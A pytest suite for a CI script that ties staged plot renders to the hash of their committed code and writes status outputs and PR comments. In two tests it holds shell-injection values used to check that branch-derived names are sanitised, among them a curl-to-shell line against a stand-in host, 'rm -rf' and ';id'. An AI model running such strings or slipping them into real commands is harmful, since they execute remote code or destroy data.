"""Tests for automation.scripts.render_hash, the staged renders' tie to their code (P2a, P2b).

The render hash ignores only the header score: the generator's own
`Quality: N/100`, impl-generate's reset to `pending` and the review's blind
copy hash alike, while any other byte of the file changes it. The code hash
ignores the whole header, the block impl-review's writer replaces, and nothing
else: a JavaScript directive and every line of code count. `check` reports
match, mismatch, missing or unreadable, never fails, and writes a PR comment
for everything but a match. Only a match lets the review run: every other
result stops it and names its cause, and a failed download also asks for
another run. The script also runs as the workflow-ref copy, next to its own
regen_gate.py and impl_header.py.
"""

from __future__ import annotations

import hashlib
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

from automation.scripts import regen_gate
from automation.scripts.impl_header import replace_js_header
from automation.scripts.render_hash import (
    CAUSE_CONTENT,
    CAUSE_FETCH,
    CAUSE_HEAD,
    CAUSE_MISMATCH,
    CAUSE_MISSING,
    CODE_NAME,
    FORM_CODE,
    FORM_LEGACY,
    KEEP_CODE,
    LANGUAGES,
    MARKER,
    RETRY_LABEL,
    STOP_LABEL,
    UNVERIFIED_CODE,
    code_hash,
    compare,
    main,
    read_hash,
    read_hashes,
    render_hash,
    strip_header,
)


TOOLS = Path(__file__).resolve().parents[4] / "automation" / "scripts"
HEAD = "0123456789abcdef0123456789abcdef01234567"
# What `check` writes to $GITHUB_OUTPUT for a match: every key, the cause and the keep code empty.
MATCH_OUTPUT = "status=match\nstop=false\ncause=\nretry=false\ncode=\n"


def _outputs(text: str) -> dict[str, str]:
    return dict(line.split("=", 1) for line in text.splitlines())


BODY = "import os\n\nTHEME = os.getenv('ANYPLOT_THEME', 'light')\n"


def _python(score: str, tail: str = " | Created: 2026-11-09", body: str = BODY) -> bytes:
    return f'""" anyplot.ai\nscatter-basic: Basic Scatter Plot\nLibrary: matplotlib | Python 3.14\nQuality: {score}{tail}\n"""\n\n{body}'.encode()


# What impl-review's header commit turns `_python("pending")` into: another
# first line, the full versions, the score.
REVIEWED = (
    '""" anyplot.ai\nscatter-basic: Basic Scatter Plot\nLibrary: matplotlib 3.10.3 | Python 3.14.10\n'
    f'Quality: 87/100 | Updated: 2026-11-15\n"""\n\n{BODY}'
).encode()

# One file per language as the generator commits it, and as it stands after
# impl-review's header commit.
R_CODE = "library(ggplot2)\n\n# The data\nx <- 1\n"
JULIA_CODE = "using CairoMakie\n\n# The data\nx = 1\n"
JS_CODE = "const t = window.ANYPLOT_TOKENS;\n// The data\nconst value = 68;\n"
SQUARE = "//# anyplot-orientation: square\n"
JS_NEW_HEADER = (
    "// anyplot.ai\n// gauge-basic: Basic Gauge Chart\n// Library: d3 7.9.0 | JavaScript 22.23.3\n"
    "// Quality: 93/100 | Updated: 2026-11-15"
)
JS_OLD_HEADER = (
    "// anyplot.ai\n// gauge-basic: Basic Gauge Chart\n// Library: d3 | JavaScript 22\n"
    "// Quality: pending | Created: 2026-11-15\n"
)
PAIRS = {
    "python": (_python("pending").decode(), REVIEWED.decode()),
    "r": (
        "#' anyplot.ai\n#' gauge-basic: Basic Gauge Chart\n#' Library: ggplot2 | R 4.5\n#' Quality: pending | Created: 2026-11-15\n\n"
        + R_CODE,
        "#' anyplot.ai\n#' gauge-basic: Basic Gauge Chart\n#' Library: ggplot2 4.0.1 | R 4.5.2\n#' Quality: 93/100 | Updated: 2026-11-15\n\n"
        + R_CODE,
    ),
    "julia": (
        "# anyplot.ai\n# gauge-basic: Basic Gauge Chart\n# Library: makie | Julia 1.12\n# Quality: pending | Created: 2026-11-15\n\n"
        + JULIA_CODE,
        "# anyplot.ai\n# gauge-basic: Basic Gauge Chart\n# Library: makie 0.24.6 | Julia 1.12.1\n# Quality: 93/100 | Updated: 2026-11-15\n\n"
        + JULIA_CODE,
    ),
    "javascript": (JS_OLD_HEADER + SQUARE + "\n" + JS_CODE, JS_NEW_HEADER + "\n" + SQUARE + "\n" + JS_CODE),
}


class TestRenderHash:
    def test_the_header_score_never_changes_the_hash(self):
        pending = render_hash(_python("pending"))
        assert render_hash(_python("87/100")) == pending
        assert render_hash(_python("0/100")) == pending
        assert render_hash(_python("92/100", tail=" | Created: 2026-11-09")) == pending

    def test_the_hash_is_the_sha256_of_the_pending_form(self):
        text = _python("87/100").decode()
        expected = hashlib.sha256(regen_gate.reset_header_score(text).encode()).hexdigest()
        assert render_hash(_python("87/100")) == expected

    @pytest.mark.parametrize(
        "other",
        [
            _python("pending", body=BODY.replace("light", "dark")),  # code
            _python("pending", body=BODY + "\n"),  # one byte
            _python("pending", tail=" | Updated: 2026-11-09"),  # the header's date
            _python("pending").replace(b"Library: matplotlib |", b"Library: matplotlib 3.10.3 |"),
        ],
        ids=["code", "trailing-newline", "date", "library-line"],
    )
    def test_every_other_byte_counts(self, other):
        # The review's header writer rewrites the Library and date lines too, so
        # after that commit the head has another render hash. The code hash is
        # what still ties it to its renders (TestCodeHash).
        assert render_hash(other) != render_hash(_python("pending"))

    def test_a_score_outside_the_header_still_counts(self):
        body = BODY + "\n" * 20 + "# Quality: 50/100\n"
        assert render_hash(_python("pending", body=body)) != render_hash(
            _python("pending", body=body.replace("50/100", "51/100"))
        )

    def test_line_endings_and_non_utf8_bytes_hash_as_they_are(self):
        crlf = _python("87/100").replace(b"\n", b"\r\n")
        assert render_hash(crlf) == render_hash(_python("pending").replace(b"\n", b"\r\n"))
        assert render_hash(crlf) != render_hash(_python("pending"))
        assert render_hash(b"x = '\xff'\n") != render_hash(b"x = '\xfe'\n")


class TestCodeHash:
    """The code hash: blind to the header impl-review rewrites, and to nothing else."""

    @pytest.mark.parametrize("language", LANGUAGES)
    def test_the_header_commit_never_changes_it(self, language):
        generated, reviewed = PAIRS[language]
        assert render_hash(generated.encode()) != render_hash(reviewed.encode())
        assert code_hash(generated.encode(), language) == code_hash(reviewed.encode(), language)

    @pytest.mark.parametrize("language", LANGUAGES)
    def test_a_changed_line_of_code_changes_it(self, language):
        generated, reviewed = PAIRS[language]
        edited = reviewed.replace("x <- 1", "x <- 2").replace("x = 1", "x = 2")
        edited = edited.replace("'light'", "'dark'").replace("value = 68", "value = 69")
        assert edited != reviewed
        assert code_hash(edited.encode(), language) != code_hash(generated.encode(), language)

    @pytest.mark.parametrize("language", LANGUAGES)
    def test_a_file_without_a_header_hashes_like_the_file_with_one_prepended(self, language):
        # The writer prepends its header and one line break when a file has none.
        _, reviewed = PAIRS[language]
        bare = strip_header(reviewed, language).lstrip("\n")
        assert bare != reviewed and code_hash(bare.encode(), language) == code_hash(reviewed.encode(), language)

    def test_python_reads_the_docstring_the_writer_replaces(self):
        text = _python("pending").decode()
        assert strip_header(text, "python") == "\n\n" + BODY
        # Not at the very start: the writer prepends a header and leaves this
        # docstring where it is, so it is code to the hash as well.
        late = "\n" + text
        assert strip_header(late, "python") == late
        # A second docstring belongs to the code.
        two = text.replace(BODY, '"""Notes."""\n' + BODY)
        assert code_hash(two.encode(), "python") != code_hash(text.encode(), "python")

    def test_a_comment_below_the_header_block_is_code(self):
        r_generated, _ = PAIRS["r"]
        assert code_hash(r_generated.replace("# The data", "# Other").encode(), "r") != code_hash(
            r_generated.encode(), "r"
        )

    def test_a_javascript_directive_counts(self):
        _, reviewed = PAIRS["javascript"]
        without = reviewed.replace(SQUARE, "")
        other = reviewed.replace("square", "landscape")
        hashes = {code_hash(text.encode(), "javascript") for text in (reviewed, without, other)}
        assert len(hashes) == 3

    @pytest.mark.parametrize(
        "before",
        [
            SQUARE + JS_OLD_HEADER + "\n" + JS_CODE,  # the directive above the header: the writer moves it
            JS_OLD_HEADER + SQUARE + "\n" + JS_CODE,
            JS_OLD_HEADER + SQUARE + JS_OLD_HEADER + "\n" + JS_CODE,  # a stale second block: the writer drops it
            SQUARE + "\n" + JS_CODE,  # no header at all
            JS_OLD_HEADER + "\n" + JS_CODE,  # no directive
        ],
        ids=["directive-first", "header-first", "stale-second-block", "no-header", "no-directive"],
    )
    def test_javascript_is_what_the_writer_leaves_below_its_header(self, before):
        after = replace_js_header(before, JS_NEW_HEADER)
        assert after != before
        assert code_hash(after.encode(), "javascript") == code_hash(before.encode(), "javascript")
        # Writing the header again changes nothing either.
        again = replace_js_header(after, JS_NEW_HEADER.replace("93", "95"))
        assert code_hash(again.encode(), "javascript") == code_hash(before.encode(), "javascript")

    @pytest.mark.parametrize("language", LANGUAGES)
    def test_line_endings_do_not_count(self, language):
        # The writer reads in text mode and writes "\n".
        generated, reviewed = PAIRS[language]
        crlf = generated.replace("\n", "\r\n").encode()
        assert code_hash(crlf, language) == code_hash(reviewed.encode(), language)

    def test_non_utf8_bytes_hash_as_they_are(self):
        assert code_hash(b"x = '\xff'\n", "python") != code_hash(b"x = '\xfe'\n", "python")

    @pytest.mark.parametrize(
        ("language", "generated"),
        [
            ("python", "#!/usr/bin/env python3\n" + _python("85/100").decode()),
            ("python", _python("85/100").decode().replace('"""', "'''")),
            ("r", "# anyplot.ai\n# Quality: 85/100 | Created: 2026-11-15\n\n" + R_CODE),
            ("julia", "#' anyplot.ai\n#' Quality: 85/100 | Created: 2026-11-15\n\n" + JULIA_CODE),
            ("javascript", "'use strict';\n" + JS_OLD_HEADER.replace("pending", "85/100") + "\n" + JS_CODE),
        ],
        ids=[
            "python-shebang",
            "python-single-quotes",
            "r-hash-header",
            "julia-roxygen-header",
            "javascript-code-first",
        ],
    )
    def test_the_score_never_counts_even_outside_the_header_block(self, language, generated):
        # impl-generate stages the hash of the generator's file and commits the
        # reset form; here the score line is not in the block strip_header removes.
        committed = regen_gate.reset_header_score(generated)
        assert committed != generated and "Quality: 85/100" in strip_header(generated, language)
        assert code_hash(generated.encode(), language) == code_hash(committed.encode(), language)
        assert code_hash(generated.replace("85/100", "91/100").encode(), language) == code_hash(
            committed.encode(), language
        )

    def test_a_score_shaped_line_deep_in_the_code_still_counts(self):
        # Only header lines are reset (regen_gate.HEADER_LINES), on both sides alike.
        body = BODY + "\n" * 20 + "# Quality: 50/100\n"
        assert code_hash(_python("pending", body=body), "python") != code_hash(
            _python("pending", body=body.replace("50/100", "51/100")), "python"
        )

    def test_only_whole_blank_lines_around_the_code_are_ignored(self):
        text = _python("pending").decode()
        same = code_hash(text.encode(), "python")
        # Indentation of the first line of code, and spaces at the end of the last one, are code.
        indented = text.replace('"""\n\nimport os', '"""\n\n import os')
        trailing = text.rstrip("\n") + "  \n"
        assert indented != text and trailing != text
        assert code_hash(indented.encode(), "python") != same
        assert code_hash(trailing.encode(), "python") != same
        # Lines that hold nothing but whitespace, before and after the code, are not.
        padded = text.replace('"""\n\nimport os', '"""\n\n   \n\t\nimport os') + "\n  \n\n"
        assert padded != text and code_hash(padded.encode(), "python") == same

    @pytest.mark.parametrize("language", LANGUAGES)
    def test_a_file_that_is_only_a_header_hashes_like_an_empty_one(self, language):
        generated, _ = PAIRS[language]
        header_only = generated[: len(generated) - len(strip_header(generated, language))]
        assert code_hash(header_only.encode(), language) == hashlib.sha256(b"").hexdigest()


class TestCompare:
    def _files(self, tmp_path: Path, staged: bytes, head: bytes | None) -> tuple[Path, Path]:
        hash_file, source = tmp_path / "render.sha256", tmp_path / "head.py"
        (tmp_path / "rendered.py").write_bytes(staged)
        main(["write", "--source", str(tmp_path / "rendered.py"), "--language", "python", "--out", str(hash_file)])
        if head is not None:
            source.write_bytes(head)
        return hash_file, source

    def test_the_renders_of_the_committed_code_match(self, tmp_path):
        hash_file, source = self._files(tmp_path, _python("87/100"), _python("pending"))
        result = compare(hash_file, source, language="python")
        assert (result.status, result.reason, result.via, result.form) == ("match", "", "file", FORM_CODE)
        assert result.staged == result.head == render_hash(_python("pending"))
        # Only a match lets the review run, and it has no cause and no keep code.
        assert (result.stop, result.retry, result.cause, result.keep_code) == (False, False, "", "")

    def test_the_head_after_the_header_commit_matches_by_its_code(self, tmp_path):
        hash_file, source = self._files(tmp_path, _python("pending"), REVIEWED)
        result = compare(hash_file, source, language="python")
        assert (result.status, result.via, result.stop) == ("match", CODE_NAME, False)
        assert result.staged != result.head

    def test_renders_of_other_code_mismatch_and_stop(self, tmp_path):
        hash_file, source = self._files(tmp_path, _python("pending"), _python("pending", body="x = 1\n"))
        result = compare(hash_file, source, language="python")
        assert (result.status, result.form, result.stop) == ("mismatch", FORM_CODE, True)
        assert (result.cause, result.retry, result.keep_code) == (CAUSE_MISMATCH, False, KEEP_CODE)

    def test_a_one_line_file_matches_by_its_render_hash_and_stops_on_anything_else(self, tmp_path):
        """The writer has written two lines since the code hash exists, so a one-line file is a leftover."""
        hash_file, source = self._files(tmp_path, _python("87/100"), _python("pending"))
        hash_file.write_text(hash_file.read_text(encoding="utf-8").splitlines()[0] + "\n", encoding="utf-8")
        exact = compare(hash_file, source, language="python")
        assert (exact.status, exact.via, exact.form, exact.stop) == ("match", "file", FORM_LEGACY, False)
        source.write_bytes(_python("pending", body="x = 1\n"))
        other = compare(hash_file, source, language="python")
        assert (other.status, other.form, other.stop, other.cause) == ("mismatch", FORM_LEGACY, True, CAUSE_MISMATCH)
        assert other.keep_code == KEEP_CODE
        # It cannot tell the review's header commit from other code, so that stops as well: before
        # this rule merges, no open PR may still carry a one-line file.
        source.write_bytes(REVIEWED)
        hash_file.write_text(f"{render_hash(_python('pending'))}  x.py\n", encoding="utf-8")
        assert compare(hash_file, source, language="python").stop

    @pytest.mark.parametrize("language", ["", "cobol"])
    def test_without_a_known_language_the_code_hash_is_not_read(self, tmp_path, language):
        hash_file, source = self._files(tmp_path, _python("pending"), REVIEWED)
        result = compare(hash_file, source, language=language)
        assert (result.status, result.form, result.stop) == ("mismatch", FORM_LEGACY, True)

    @pytest.mark.parametrize(
        "second",
        ["", "not-a-hash  code\n", "{code}  other\n", "{code}\n", "{code}  code  extra\n"],
        ids=["absent", "no-hash", "other-name", "no-name", "three-fields"],
    )
    def test_only_a_code_line_of_this_writer_counts(self, tmp_path, second):
        hash_file, _ = self._files(tmp_path, _python("pending"), None)
        staged, code = read_hashes(hash_file)
        assert staged == render_hash(_python("pending")) and code == code_hash(_python("pending"), "python")
        hash_file.write_text(f"{staged}  x.py\n" + second.format(code=code), encoding="utf-8")
        assert read_hashes(hash_file) == (staged, None)

    def test_a_missing_hash_file(self, tmp_path):
        source = tmp_path / "head.py"
        source.write_bytes(_python("pending"))
        result = compare(tmp_path / "absent", source, language="python")
        assert (result.status, result.staged, result.reason) == ("missing", "", "no render.sha256 in staging")
        assert result.head == render_hash(_python("pending"))
        # The writers fail their run when they cannot stage the hash, so these renders are not this run's.
        assert (result.stop, result.retry, result.cause, result.keep_code) == (
            True,
            False,
            CAUSE_MISSING,
            UNVERIFIED_CODE,
        )

    @pytest.mark.parametrize("content", ["", "not-a-hash  plots/x.py\n", "ABC" * 30])
    def test_a_file_without_a_hash_is_unreadable(self, tmp_path, content):
        (tmp_path / "render.sha256").write_text(content, encoding="utf-8")
        (tmp_path / "head.py").write_bytes(_python("pending"))
        result = compare(tmp_path / "render.sha256", tmp_path / "head.py", language="python")
        assert (result.status, result.stop, result.retry, result.cause) == ("unreadable", True, False, CAUSE_CONTENT)
        assert result.keep_code == UNVERIFIED_CODE
        assert read_hash(tmp_path / "render.sha256") is None

    def test_an_unreadable_head_stops_and_a_failed_download_asks_for_another_run(self, tmp_path):
        hash_file, _ = self._files(tmp_path, _python("pending"), None)
        absent = compare(hash_file, tmp_path / "absent", language="python")
        assert (absent.status, absent.stop, absent.retry, absent.cause) == ("unreadable", True, False, CAUSE_HEAD)
        # A failed download says nothing about the renders: the review does not run, but it is
        # worth another run, where every other cause parks the PR.
        failed = compare(hash_file, tmp_path / "rendered.py", fetch_error="HTTP 503\nretry", language="python")
        assert failed.status == "unreadable" and failed.reason == "staging could not be read (HTTP 503 retry)"
        assert (failed.stop, failed.retry, failed.cause, failed.keep_code) == (True, True, CAUSE_FETCH, UNVERIFIED_CODE)
        # The download's failure wins over whatever an old file on disk says.
        assert compare(tmp_path / "absent", tmp_path / "rendered.py", fetch_error="x", language="python").retry

    def test_only_a_failed_download_is_retried(self, tmp_path):
        """Every cause stops; `retry` is the one that does not park the PR."""
        hash_file, source = self._files(tmp_path, _python("pending"), _python("pending", body="x = 1\n"))
        garbled = tmp_path / "garbled"
        garbled.write_text("nothing\n", encoding="utf-8")
        results = {
            CAUSE_MISMATCH: compare(hash_file, source, language="python"),
            CAUSE_MISSING: compare(tmp_path / "absent", source, language="python"),
            CAUSE_CONTENT: compare(garbled, source, language="python"),
            CAUSE_HEAD: compare(hash_file, tmp_path / "absent", language="python"),
            CAUSE_FETCH: compare(hash_file, source, fetch_error="503", language="python"),
        }
        assert {cause: result.cause for cause, result in results.items()} == {cause: cause for cause in results}
        assert all(result.stop for result in results.values())
        assert [cause for cause, result in results.items() if result.retry] == [CAUSE_FETCH]
        assert {result.keep_code for cause, result in results.items() if cause != CAUSE_MISMATCH} == {UNVERIFIED_CODE}


class TestCli:
    def _check(
        self, tmp_path: Path, monkeypatch, staged: bytes | None, head: bytes, *extra: str, legacy: bool = False
    ) -> tuple[str, str, Path]:
        output, summary = tmp_path / "output", tmp_path / "summary"
        monkeypatch.setenv("GITHUB_OUTPUT", str(output))
        monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
        (tmp_path / "head.py").write_bytes(head)
        hash_file = tmp_path / "render.sha256"
        if staged is not None:
            (tmp_path / "rendered.py").write_bytes(staged)
            main(["write", "--source", str(tmp_path / "rendered.py"), "--language", "python", "--out", str(hash_file)])
            if legacy:
                hash_file.write_text(hash_file.read_text(encoding="utf-8").splitlines()[0] + "\n", encoding="utf-8")
        body = tmp_path / "comment.md"
        args = ["check", "--hash", str(hash_file), "--source", str(tmp_path / "head.py"), "--language", "python"]
        assert main([*args, "--head", HEAD, "--run-url", "https://run/1", "--comment-out", str(body), *extra]) == 0
        return output.read_text(encoding="utf-8"), summary.read_text(encoding="utf-8"), body

    def test_write_uses_the_sha256sum_format(self, tmp_path, capsys):
        (tmp_path / "x.py").write_bytes(_python("pending"))
        main(["write", "--source", str(tmp_path / "x.py"), "--language", "python", "--out", str(tmp_path / "h")])
        digest, code = render_hash(_python("pending")), code_hash(_python("pending"), "python")
        assert (tmp_path / "h").read_text(encoding="utf-8") == f"{digest}  {tmp_path / 'x.py'}\n{code}  code\n"
        out = capsys.readouterr().out
        assert f"::notice::render_hash sha256={digest[:12]} code={code[:12]} language=python" in out

    def test_code_prints_the_code_hash_alone(self, tmp_path, capsys):
        (tmp_path / "x.py").write_bytes(_python("pending"))
        assert main(["code", "--source", str(tmp_path / "x.py"), "--language", "python"]) == 0
        assert capsys.readouterr().out == f"{code_hash(_python('87/100'), 'python')}\n"

    @pytest.mark.parametrize("language", [[], ["--language", "cobol"]], ids=["absent", "unknown"])
    def test_write_fails_without_a_known_language(self, tmp_path, language):
        # A one-line file reads the review's own header commit as a mismatch, so half a file must not be written.
        (tmp_path / "x.py").write_bytes(_python("pending"))
        with pytest.raises(SystemExit) as exc:
            main(["write", "--source", str(tmp_path / "x.py"), "--out", str(tmp_path / "h"), *language])
        assert exc.value.code == 2 and not (tmp_path / "h").exists()

    def test_a_match_writes_no_comment(self, tmp_path, monkeypatch, capsys):
        output, summary, body = self._check(tmp_path, monkeypatch, _python("87/100"), _python("pending"))
        assert output == MATCH_OUTPUT
        assert "**Render hash:** match: the staged renders come from the implementation at `0123456`." in summary
        assert not body.exists()
        assert "::notice::render_hash status=match" in capsys.readouterr().out

    def test_a_match_by_the_code_says_so(self, tmp_path, monkeypatch, capsys):
        output, summary, body = self._check(tmp_path, monkeypatch, _python("pending"), REVIEWED)
        assert output == MATCH_OUTPUT
        assert "only the file header differs" in summary
        assert not body.exists()
        assert "head=0123456 via=code form=two-line" in capsys.readouterr().out

    def test_a_mismatch_stops_a_first_generation(self, tmp_path, monkeypatch, capsys):
        output, summary, body = self._check(
            tmp_path,
            monkeypatch,
            _python("pending"),
            _python("pending", body="x\n"),
            "--spec-id",
            "scatter-basic",
            "--library",
            "matplotlib",
        )
        assert output == "status=mismatch\nstop=true\ncause=mismatch\nretry=false\ncode=render_mismatch\n"
        assert "**Render hash:** mismatch at `0123456`" in summary and "the review does not run" in summary
        assert (
            "::warning::render_hash status=mismatch head=0123456 form=two-line stop=true cause=mismatch retry=false:"
            in capsys.readouterr().out
        )
        text = body.read_text(encoding="utf-8")
        assert text.splitlines()[0] == MARKER.format(status="mismatch", cause="mismatch", head=HEAD)
        assert "## :warning: Staged renders do not match this code" in text
        assert render_hash(_python("pending"))[:12] in text
        assert "The review did not run" in text
        # The comment is posted before the label is added, so it does not say the label is on.
        assert f"The review run labels this PR `{STOP_LABEL}` and ends as failed; the PR stays open" in text
        assert "gh workflow run bulk-generate.yml -f specification_id=scatter-basic -f library=matplotlib" in text
        # A forced or adopted run takes this path too, and the plain command would not repeat it.
        assert "forced or adopted from a branch, repeat that run instead" in text
        assert "`-f regen_gate=false`" in text and "`-f source_ref=<the ref>`" in text
        assert KEEP_CODE not in text and UNVERIFIED_CODE not in text and RETRY_LABEL not in text
        assert text.endswith(":robot: *[impl-review](https://run/1)*\n")
        # Repair reads the last comment that contains "AI Review" as its feedback.
        assert "AI Review" not in text

    def test_a_mismatch_on_a_regeneration_names_the_keep(self, tmp_path, monkeypatch):
        output, _, body = self._check(
            tmp_path, monkeypatch, _python("pending"), _python("pending", body="x\n"), "--regeneration"
        )
        assert _outputs(output)["code"] == KEEP_CODE
        text = body.read_text(encoding="utf-8")
        assert "The review did not run" in text and f"(`{KEEP_CODE}`)" in text
        assert STOP_LABEL not in text and RETRY_LABEL not in text and "bulk-generate" not in text

    def test_a_mismatch_against_a_one_line_file_stops_and_says_what_the_file_is(self, tmp_path, monkeypatch, capsys):
        output, summary, body = self._check(
            tmp_path, monkeypatch, _python("pending"), _python("pending", body="x\n"), legacy=True
        )
        assert _outputs(output) == {
            "status": "mismatch",
            "stop": "true",
            "cause": "mismatch",
            "retry": "false",
            "code": KEEP_CODE,
        }
        assert "the review does not run" in summary
        assert "form=legacy stop=true cause=mismatch" in capsys.readouterr().out
        text = body.read_text(encoding="utf-8")
        assert "The file holds no code hash that this check can read." in text
        assert "left from an older run or was changed afterwards" in text
        assert "The review did not run" in text and f"`{STOP_LABEL}`" in text

    def test_a_damaged_code_line_is_not_called_a_one_line_file(self, tmp_path, monkeypatch):
        """Two lines, the second not a code hash: the comment must not say the file holds one hash."""
        self._check(tmp_path, monkeypatch, _python("pending"), _python("pending"))
        hash_file = tmp_path / "render.sha256"
        first = hash_file.read_text(encoding="utf-8").splitlines()[0]
        hash_file.write_text(f"{first}\nnot-a-hash  code\n", encoding="utf-8")
        (tmp_path / "head.py").write_bytes(_python("pending", body="x\n"))
        (tmp_path / "output").unlink()
        body = tmp_path / "comment.md"
        check = ["check", "--hash", str(hash_file), "--source", str(tmp_path / "head.py"), "--language", "python"]
        assert main([*check, "--head", HEAD, "--comment-out", str(body)]) == 0
        assert _outputs((tmp_path / "output").read_text(encoding="utf-8"))["cause"] == "mismatch"
        text = body.read_text(encoding="utf-8")
        assert "holds no code hash that this check can read" in text and "one hash only" not in text

    # What each cause but a mismatch says: the finding, and where the PR goes.
    CAUSES = {
        "missing": ("missing", "Staging holds no `render.sha256` for this PR"),
        "content": ("unreadable", "render.sha256 holds no sha256"),
        "fetch": ("unreadable", "could not be downloaded after three attempts"),
    }

    def _cause(self, tmp_path: Path, monkeypatch, cause: str, *extra: str) -> tuple[dict[str, str], str]:
        staged = None if cause == "missing" else _python("pending")
        args = [*extra, "--spec-id", "scatter-basic", "--library", "matplotlib"]
        if cause == "fetch":
            args.append("--fetch-error=ServiceException: 503")
        output, summary, body = self._check(tmp_path, monkeypatch, staged, _python("pending", body="x\n"), *args)
        if cause == "content":
            # Checked again against a file that holds no hash.
            (tmp_path / "render.sha256").write_text("garbled\n", encoding="utf-8")
            (tmp_path / "output").unlink()
            check = ["check", "--hash", str(tmp_path / "render.sha256"), "--source", str(tmp_path / "head.py")]
            check += ["--language", "python", "--head", HEAD, "--comment-out", str(body), *args]
            assert main(check) == 0
            output = (tmp_path / "output").read_text(encoding="utf-8")
        assert "the review does not run" in summary
        return _outputs(output), body.read_text(encoding="utf-8")

    @pytest.mark.parametrize("cause", sorted(CAUSES))
    def test_a_first_generation_is_parked_or_retried_by_cause(self, tmp_path, monkeypatch, cause):
        status, finding = self.CAUSES[cause]
        outputs, text = self._cause(tmp_path, monkeypatch, cause)
        retry = cause == "fetch"
        assert outputs == {
            "status": status,
            "stop": "true",
            "cause": cause,
            "retry": "true" if retry else "false",
            "code": UNVERIFIED_CODE,
        }
        assert text.splitlines()[0] == MARKER.format(status=status, cause=cause, head=HEAD)
        assert "## :warning: Staged renders not checked against this code" in text
        assert finding in text and "The review did not run" in text
        if retry:
            # The storage failed, the renders were not judged: a failed review, which the watchdog re-runs.
            assert f"labels the PR `{RETRY_LABEL}`" in text and "the watchdog starts the review again once" in text
            # One rescue per PR, and none for a parked one: the comment must not promise more.
            assert f"Unless the PR is already parked with `{STOP_LABEL}`" in text
            assert "If it has already rescued this PR (`ai-review-rescued`)" in text
            assert "gh workflow run impl-review.yml -f pr_number=<this PR's number>\n" in text
            assert "bulk-generate" not in text
        else:
            assert f"labels this PR `{STOP_LABEL}` and ends as failed; the PR stays open" in text
            assert "gh workflow run bulk-generate.yml -f specification_id=scatter-basic -f library=matplotlib" in text
            assert RETRY_LABEL not in text
        assert UNVERIFIED_CODE not in text and "regen gate keeps" not in text

    @pytest.mark.parametrize("cause", sorted(CAUSES))
    def test_a_regeneration_is_kept_whatever_the_cause(self, tmp_path, monkeypatch, cause):
        """A gated regeneration never gets a label: a failed download is a returning keep as well."""
        outputs, text = self._cause(tmp_path, monkeypatch, cause, "--regeneration")
        assert (outputs["stop"], outputs["code"]) == ("true", UNVERIFIED_CODE)
        assert f"The regen gate keeps the live implementation (`{UNVERIFIED_CODE}`) and closes this PR" in text
        assert "the pair returns after the attempt window" in text
        assert STOP_LABEL not in text and RETRY_LABEL not in text and "bulk-generate" not in text

    def test_a_missing_hash_says_whose_the_renders_are(self, tmp_path, monkeypatch):
        output, _, body = self._check(tmp_path, monkeypatch, None, _python("pending"))
        assert _outputs(output)["status"] == "missing"
        text = body.read_text(encoding="utf-8")
        assert "nothing ties its renders to the implementation at `0123456`" in text
        # Every way staging ends up without a hash, this PR's own failed run included.
        assert "did not finish (it failed or was cancelled before it wrote the hash)" in text
        assert "left from an earlier run or were put there by hand, or nothing was staged at all" in text
        assert "not staged by this PR's own run" not in text

    @pytest.mark.parametrize(
        ("spec_id", "library"),
        [
            ("x;curl${IFS}evil|sh", "matplotlib"),
            ("scatter-basic", "matplotlib`id`"),
            ("scatter-basic\n```\nrm -rf", "matplotlib"),
            ("Scatter_Basic", "matplotlib"),
            ("scatter-basic-", "matplotlib"),
        ],
        ids=["shell", "backticks", "fence-break", "not-a-slug", "trailing-dash"],
    )
    def test_the_command_takes_no_name_that_is_not_a_slug(self, tmp_path, monkeypatch, spec_id, library):
        """Both names come from the PR's branch, which a fork chooses, and the reader copies the command."""
        _, _, body = self._check(
            tmp_path, monkeypatch, None, _python("pending"), "--spec-id", spec_id, "--library", library
        )
        text = body.read_text(encoding="utf-8")
        assert "gh workflow run bulk-generate.yml -f specification_id=<spec-id> -f library=<library>\n" in text
        assert spec_id not in text and library not in text
        assert text.count("```") == 2

    @pytest.mark.parametrize(
        ("number", "written"),
        [
            ("13122", "13122"),
            ("", "<this PR's number>"),
            ("12;id", "<this PR's number>"),
            ("１２", "<this PR's number>"),
        ],
        ids=["number", "absent", "shell", "not-ascii"],
    )
    def test_the_rerun_command_takes_digits_only(self, tmp_path, monkeypatch, number, written):
        _, _, body = self._check(
            tmp_path,
            monkeypatch,
            _python("pending"),
            _python("pending"),
            "--fetch-error=ServiceException: 503",
            f"--pr-number={number}",
        )
        text = body.read_text(encoding="utf-8")
        assert f"gh workflow run impl-review.yml -f pr_number={written}\n" in text
        assert ";id" not in text

    def test_an_unreadable_head_stops_like_a_mismatch(self, tmp_path, monkeypatch):
        output, _, body = self._check(tmp_path, monkeypatch, _python("pending"), _python("pending"))
        (tmp_path / "output").unlink()
        check = ["check", "--hash", str(tmp_path / "render.sha256"), "--source", str(tmp_path / "absent.py")]
        assert main([*check, "--language", "python", "--head", HEAD, "--comment-out", str(body)]) == 0
        outputs = _outputs((tmp_path / "output").read_text(encoding="utf-8"))
        assert (outputs["status"], outputs["cause"], outputs["retry"], outputs["code"]) == (
            "unreadable",
            "head",
            "false",
            UNVERIFIED_CODE,
        )
        text = body.read_text(encoding="utf-8")
        assert "the implementation at the head could not be read" in text and f"`{STOP_LABEL}`" in text

    def test_a_usage_error_exits_2(self):
        with pytest.raises(SystemExit) as exc:
            main(["check", "--hash", "x"])
        assert exc.value.code == 2


@pytest.mark.parametrize(
    ("language", "name", "content", "copies"),
    [
        ("python", "x.py", _python("87/100").decode(), ("render_hash.py", "regen_gate.py")),
        ("javascript", "x.js", PAIRS["javascript"][0], ("render_hash.py", "regen_gate.py", "impl_header.py")),
    ],
    ids=["python", "javascript"],
)
def test_runs_as_the_workflow_ref_copy_next_to_its_own_modules(tmp_path, language, name, content, copies):
    """The workflows run a copy beside copies of its modules, never the checkout's package.

    Python, R and Julia need regen_gate.py alone; JavaScript also impl_header.py.
    """
    for module in copies:
        shutil.copy(TOOLS / module, tmp_path / module)
    (tmp_path / name).write_text(content, encoding="utf-8")
    command = [sys.executable, "-I", str(tmp_path / "render_hash.py"), "write", "--source", name]
    result = subprocess.run(
        [*command, "--language", language, "--out", "render.sha256"], cwd=tmp_path, capture_output=True, text=True
    )
    assert result.returncode == 0, result.stderr
    staged, code = read_hashes(tmp_path / "render.sha256")
    assert staged == render_hash(regen_gate.reset_header_score(content).encode())
    assert code == code_hash(content.encode(), language)


